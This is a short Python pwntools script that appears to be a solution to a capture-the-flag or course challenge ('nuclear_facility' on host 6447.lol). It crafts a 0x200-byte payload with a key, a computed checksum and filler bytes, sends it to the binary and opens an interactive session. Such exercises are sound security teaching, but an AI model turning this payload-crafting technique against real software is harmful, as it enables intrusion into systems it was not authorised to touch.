from pwn import *

host = "6447.lol"
port = "5002"
local = "./nuclear_facility"
from pwn import *

# p = remote(host, port)
p = process(local)

p.sendline(b'U')
key = b'FW12'
expect = b'\x33\x00'
expect += b'\x38\x00'
expect += b'\x32\x00' * 32
expect += b'\x32\x59'
expect += b'\x32\x54'
expect += b'\x35\x00'
print(sum(expect))

total_count = b'\x33'
total_count += b'\x38'
total_count += b'\x32\x00' * 32
total_count += b'\x32\x59'
total_count += b'\x32\x54'
total_count += b'\x35'
print(list(total_count))
sum_value = sum(total_count) % 256

print(sum_value)
# print(sum_value.to_bytes(2, 'little'))
result = sum_value.to_bytes(2, 'little').ljust(2, b'\x00')

print(list(result))
input_len = len(key) + len(result) + len(expect)
payload = key + result + expect + b'\x00' * (0x200 - input_len)
# pause()
p.send(payload)
# pause()
p.sendline(b'E')
p.interactive()